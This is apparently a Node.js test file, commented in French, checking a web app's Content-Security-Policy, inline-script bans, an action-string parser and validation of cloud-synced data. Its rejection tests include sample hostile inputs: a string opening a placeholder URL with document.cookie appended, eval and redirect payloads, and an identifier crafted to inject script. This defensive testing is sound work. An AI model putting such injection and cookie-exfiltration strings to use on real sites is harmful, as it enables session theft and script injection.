// Sécurité : actions sans script en ligne (js/actions.js), CSP, en-têtes HTTP, validation des données en ligne.
'use strict';
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { chargerApp } = require('./harness.js');

const RACINE = path.join(__dirname, '..');
const lire = f => fs.readFileSync(path.join(RACINE, f), 'utf8');
const cspMeta = () => /http-equiv="Content-Security-Policy" content="([^"]+)"/.exec(lire('index.html'))[1];

test('CSP : aucun script en ligne autorisé, et _headers reprend exactement la même politique', () => {
  const meta = cspMeta();
  assert.match(meta, /script-src 'self';/);
  assert.doesNotMatch(meta, /script-src[^;]*unsafe-(inline|eval)/);
  const entete = /Content-Security-Policy: (.+)/.exec(lire('_headers'))[1].trim();
  assert.equal(entete, `${meta}; frame-ancestors 'none'`);
  assert.match(lire('_headers'), /X-Frame-Options: DENY/);
});

test('index.html et les gabarits JS ne contiennent ni gestionnaire en ligne ni script en ligne', () => {
  const html = lire('index.html');
  assert.equal(/<script(?![^>]*\bsrc=)[^>]*>/.test(html), false, 'balise <script> sans src');
  const fichiers = ['index.html', ...fs.readdirSync(path.join(RACINE, 'js')).map(f => 'js/' + f)];
  for (const f of fichiers) {
    const code = lire(f).split('\n').filter(l => !/^\s*(\/\/|<!--)/.test(l)).join('\n');
    assert.equal(/[\s"'`]on[a-z]+=["'`$]/.test(code), false, `gestionnaire en ligne dans ${f}`);
  }
});

test('actions : chaque data-on* du code se lit et vise une fonction de l\'application', () => {
  const app = chargerApp('2026-12-07');
  const fichiers = ['index.html', ...fs.readdirSync(path.join(RACINE, 'js')).map(f => 'js/' + f)];
  let n = 0;
  for (const f of fichiers) {
    const code = lire(f).split('\n').filter(l => !/^\s*(\/\/|<!--)/.test(l)).join('\n'); // hors commentaires
    for (const m of code.matchAll(/data-on(?:click|change|input|keydown)="([^"]*)"/g)) {
      if (/^\$\{[^}]*\}$/.test(m[1]) || m[1].includes('…')) continue; // ${edit} : texte construit à part (pea.js)
      const src = m[1].replace(/\$\{[^}]*\}/g, '0'); // valeur interpolée : identifiant validé ou nombre
      app.ctx.__src = src;
      app.run(`actionParse(__src).forEach(function v(i){ if (i.k==='si') v(i.alors); if (i.k==='appel') actionFonction(i.fn); })`);
      n++;
    }
  }
  assert.ok(n > 300, `${n} actions vérifiées`);
});

test('actions : les formes dangereuses sont refusées', () => {
  const app = chargerApp('2026-12-07');
  const refuse = src => { app.ctx.__src = src; assert.throws(() => app.run(`actionParse(__src).forEach(function v(i){ if (i.k==='si') v(i.alors); if (i.k==='appel') actionFonction(i.fn); })`), undefined, src); };
  refuse("open('https://exemple.invalid/?'+document.cookie)"); // concaténation
  refuse("eval('1')");                                         // fonction native
  refuse("encodeURIComponent('x')");                           // fonction native
  refuse('location.href=\'https://exemple.invalid\'');         // affectation
  refuse('closeModal(window.x)');                              // variable globale quelconque
  refuse('closeModal(this.ownerDocument)');                    // propriété non autorisée
  refuse('closeModal(\'a\')`');                                // caractère inattendu
});

test('actions : arguments, plusieurs appels, event.key et arrêt de propagation', () => {
  const app = chargerApp('2026-12-07');
  app.run(`globalThis.__appels = []; function __f(...a) { __appels.push(a); }`);
  const ev = { key: 'Enter', stops: 0, stopPropagation() { this.stops++; }, preventDefault() {} };
  const el = { value: 'v', checked: true, dataset: { ref: 'r1' } };
  app.ctx.__ev = ev; app.ctx.__el = el;
  app.run(`actionExecuter(actionParse("event.stopPropagation();__f('a', -1, 0.625, null, this.value, this.checked, this.dataset.ref, {dst:'p:x'}); if(event.key==='Enter')__f(1)"), __el, __ev)`);
  const appels = app.run('__appels');
  assert.equal(ev.stops, 1);
  assert.deepEqual(JSON.parse(JSON.stringify(appels)), [['a', -1, 0.625, null, 'v', true, 'r1', { dst: 'p:x' }], [1]]);
});

test('données en ligne : un identifiant piégé est refusé, rien n\'est chargé ni réenregistré', async () => {
  const app = chargerApp('2026-12-07');
  const piege = { objectifs: [{ id: "x');__xss('", label: 'o', cible: 1 }] };
  app.ctx.__ligne = { data: piege, updated_at: '2026-12-07T10:00:00Z' };
  app.run(`confirm = () => false; notify = () => {};
    currentUser = {id:'u1', email:'a@b.c'};
    sb = { from: () => ({ select: () => ({ eq: () => ({ maybeSingle: async () => ({ data: __ligne, error: null }) }) }) }) };`);
  await app.run('loadCloudState()');
  assert.equal(app.run('cloudReady'), false);
  assert.equal(app.run('cloudDonneesRejetees'), true);
  assert.equal(app.run('state.objectifs.length'), 0);
  // Une restauration ou un import validés rouvrent la synchronisation.
  app.run('reprendreApresRejet()');
  assert.equal(app.run('cloudReady'), true);
  assert.equal(app.run('cloudUpdatedAt'), '2026-12-07T10:00:00Z');
});
